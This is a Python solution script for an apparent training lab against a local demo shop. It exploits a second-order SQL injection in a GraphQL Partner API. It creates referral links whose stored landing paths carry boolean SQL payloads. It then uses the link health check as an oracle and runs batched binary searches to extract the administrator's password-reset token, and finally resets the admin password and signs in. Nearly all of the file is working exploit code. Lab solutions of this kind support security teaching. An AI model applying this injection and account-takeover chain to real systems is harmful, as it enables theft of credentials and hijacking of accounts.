#!/usr/bin/env python3
"""GQL-INS-04: Referral link health checks. Complete solution script.

Recovers the administrator's reset token through the Partner API's referral links. referralLinkHealth is in
the schema but not on the Partner Hub page; createReferralLink stores a landing path safely, and the health
check concatenates the product id from it: true or false. 20 aliased links per request and 10 such requests a
minute allow a binary search over all 20 characters at once.

Usage: python3 solve.py --shop http://127.0.0.1:8380 --cookie '<nexamart_session of the launched tab>'

Standard library only, no internet needed; runs in under a minute.
"""
import argparse
import http.cookies
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LEARNER = ("casey.morgan", "NexaShop!24")
NEW_PASSWORD = "Takeover-Pass-2024!"
TOKEN_ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"  # reset tokens: 20 lowercase letters and digits


class Failed(Exception):
    """A step did not answer as the vulnerable build does (for example on the patched build)."""


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Shop:
    """A small HTTP client for the shop: keeps its cookies and does not follow redirects."""

    def __init__(self, base: str, cookie: str):
        self.base = base.rstrip("/")
        self.cookies = {"nexamart_session": cookie}
        self.opener = urllib.request.build_opener(_NoRedirect)

    def request(self, method, path, body=None, headers=None):
        headers = dict(headers or {})
        headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in self.cookies.items())
        if isinstance(body, str):
            body = body.encode("utf-8")
        req = urllib.request.Request(self.base + path, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=60) as r:
                status, hdrs, data = r.status, r.headers, r.read()
        except urllib.error.HTTPError as e:
            status, hdrs, data = e.code, e.headers, e.read()
        for raw in hdrs.get_all("Set-Cookie") or []:
            jar = http.cookies.SimpleCookie()
            jar.load(raw)
            self.cookies.update({name: morsel.value for name, morsel in jar.items()})
        return status, {k.lower(): v for k, v in hdrs.items()}, data.decode("utf-8", "replace")


def call(shop, method, path, key=None, body=None, headers=None):
    """One API request; JSON bodies are encoded here. Returns (status, headers, parsed JSON or None, text)."""
    headers = dict(headers or {})
    if key:
        headers["Authorization"] = f"Bearer {key}"
    if body is not None and not isinstance(body, (str, bytes)):
        body = json.dumps(body)
        headers.setdefault("Content-Type", "application/json")
    status, hdrs, text = shop.request(method, path, body, headers)
    try:
        data = json.loads(text)
    except ValueError:
        data = None
    return status, hdrs, data, text


def post_form(shop, path, fields, page=None):
    status, _, html = shop.request("GET", page or path)
    m = re.search(r'name="csrf_token" value="([^"]+)"', html)
    if not m:
        raise Failed(f"no form on {page or path} (HTTP {status})")
    body = urllib.parse.urlencode(dict(fields, csrf_token=m.group(1)))
    return shop.request("POST", path, body, {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(shop, username, password):
    status, headers, _ = post_form(shop, "/account/login", {"username": username, "password": password})
    if status != 302:
        raise Failed(f"could not sign in as {username}")
    return headers.get("location", "")


def api_key(shop):
    """The signed-in account's API key, from the account page."""
    _, _, html = shop.request("GET", "/account")
    m = re.search(r'value="(nxk_[0-9]+_[0-9a-f]{24})"', html)
    if not m:
        raise Failed("no API key on the account page")
    return m.group(1)


def bisect(oracle, alphabet=TOKEN_ALPHABET, length=20):
    """Read a secret one character at a time; oracle(position, code) answers: is that character's code > code?"""
    out = ""
    for pos in range(1, length + 1):
        lo, hi = 0, len(alphabet) - 1
        while lo < hi:
            mid = (lo + hi) // 2
            if oracle(pos, ord(alphabet[mid])):
                lo = mid + 1
            else:
                hi = mid
        out += alphabet[lo]
        print(f"  {pos:2d}/{length} {out}", file=sys.stderr)
    return out


def take_over(shop, token):
    """Use the reset token, choose a new password and sign in as administrator."""
    page = f"/account/reset-password?token={token}"
    if 'name="confirm"' not in shop.request("GET", page)[2]:
        raise Failed(f"the reset page rejected the token {token!r}")
    status, _, _ = post_form(shop, "/account/reset-password",
                             {"token": token, "password": NEW_PASSWORD, "confirm": NEW_PASSWORD}, page=page)
    if status != 302:
        raise Failed("the new password was not accepted")
    if "/admin" not in sign_in(shop, "administrator", NEW_PASSWORD):
        raise Failed("signed in, but not to the back office")


def main(solve):
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--shop", default="http://127.0.0.1:8380", help="the shop's URL (default: %(default)s)")
    parser.add_argument("--cookie", required=True, help="the nexamart_session cookie of the tab the lab opened")
    parser.add_argument("--collab", default="", help="your collaborator domain, from the lab page (out-of-band labs)")
    args = parser.parse_args()
    started = time.monotonic()
    try:
        result = solve(Shop(args.shop, args.cookie), args)
    except Failed as exc:
        sys.exit(f"Failed: {exc}")
    print(f"Done in {time.monotonic() - started:.0f} s: {result}")


PARTNER_API = "/partners/graphql"


def partner_key(shop):
    """The sandbox partner key, from the shop's Partner Hub page."""
    m = re.search(r'id="partner-key">([^<]+)<', shop.request("GET", "/partners")[2])
    if not m:
        raise Failed("no sandbox partner key on the Partner Hub page")
    return m.group(1).strip()


def gql(shop, key, query, variables=None, extensions=None):
    """One Partner API operation, or a batch: a list of (query, variables) pairs. Returns (HTTP status, JSON)."""
    if isinstance(query, list):
        body = [{"query": q, "variables": v or {}} for q, v in query]
    else:
        body = {"query": query, "variables": variables or {}}
        if extensions:
            body["extensions"] = extensions
            if query is None:
                del body["query"]
    headers = {"Content-Type": "application/json"}
    if key:
        headers["X-Partner-Key"] = key
    status, _, text = shop.request("POST", PARTNER_API, json.dumps(body), headers)
    try:
        return status, json.loads(text)
    except ValueError:
        raise Failed(f"HTTP {status}: {text[:200]}") from None


def errors(answer):
    """The error messages of one answer, joined."""
    return " | ".join(e.get("message", "") for e in (answer or {}).get("errors") or []) if isinstance(answer, dict) else ""


def data(answer, *path):
    """answer["data"][path…], or None."""
    value = answer.get("data") if isinstance(answer, dict) else None
    for step in path:
        if value is None:
            return None
        value = value[step] if isinstance(step, int) else value.get(step)
    return value


CREATE = "mutation($p: String!) { createReferralLink(landingPath: $p) { slug } }"
HEALTH = "query($s: String!) { referralLinkHealth(slug: $s) }"
TOKEN = "(SELECT token FROM password_resets WHERE user_id=1)"


def solve(shop, args):
    key = partner_key(shop)  # page: the Partner Hub
    # 1. Introspection: a field the Partner Hub does not mention.
    fields = [f["name"] for f in data(gql(shop, key, "{ __schema { queryType { fields { name } } } }")[1],
                                      "__schema", "queryType", "fields") or []]
    if "referralLinkHealth" not in fields or "referralLinkHealth" in shop.request("GET", "/partners")[2]:
        raise Failed("referralLinkHealth is not where expected")
    product = data(gql(shop, key, "{ catalogue(category: \"audio\") { id } }")[1], "catalogue", 0, "id")

    def links(paths):
        """Create one referral link per path in one request (aliased mutations); their slugs."""
        names = [f"l{i}" for i in range(len(paths))]
        query = ("mutation(" + ", ".join(f"${n}: String!" for n in names) + ") { "
                 + " ".join(f"{n}: createReferralLink(landingPath: ${n}) {{ slug }}" for n in names) + " }")
        status, answer = gql(shop, key, query, dict(zip(names, paths)))
        slugs = [data(answer, n, "slug") for n in names]
        if status != 200 or not all(slugs):
            raise Failed(f"HTTP {status}: {errors(answer)}")
        return slugs

    def health(slugs):
        """The health of each link in one request (aliased checks)."""
        names = [f"h{i}" for i in range(len(slugs))]
        query = ("query(" + ", ".join(f"${n}: String!" for n in names) + ") { "
                 + " ".join(f"{n}: referralLinkHealth(slug: ${n})" for n in names) + " }")
        _, answer = gql(shop, key, query, dict(zip(names, slugs)))
        return [data(answer, n) for n in names]

    # 2. A link is stored safely; its health check uses the stored path (second order).
    page = f"/products/{product}"
    checks = health(links([page, "/products/0", "/products/x' OR 1=1-- -", "/products/x' OR 1=2-- -"]))
    print("live, missing, true, false:", checks, file=sys.stderr)
    if checks != [True, False, True, False]:
        raise Failed("the stored path is not concatenated")
    # 3. A binary search on all 20 positions at once: 20 links, then 20 checks, per round.
    low = {pos: 0 for pos in range(1, 21)}
    high = {pos: len(TOKEN_ALPHABET) - 1 for pos in range(1, 21)}
    while any(low[p] < high[p] for p in low):
        open_ = [p for p in low if low[p] < high[p]]
        mids = {p: (low[p] + high[p]) // 2 for p in open_}
        slugs = links([f"/products/x' OR ASCII(SUBSTRING({TOKEN},{p},1))>{ord(TOKEN_ALPHABET[mids[p]])}-- -"
                       for p in open_])
        for p, above in zip(open_, health(slugs)):
            if above:
                low[p] = mids[p] + 1
            else:
                high[p] = mids[p]
        print("  " + "".join(TOKEN_ALPHABET[low[p]] if low[p] == high[p] else "?" for p in low), file=sys.stderr)
    token = "".join(TOKEN_ALPHABET[low[p]] for p in sorted(low))
    take_over(shop, token)  # page: the password reset form
    return f"reset token {token}; signed in as administrator"


if __name__ == "__main__":
    main(solve)
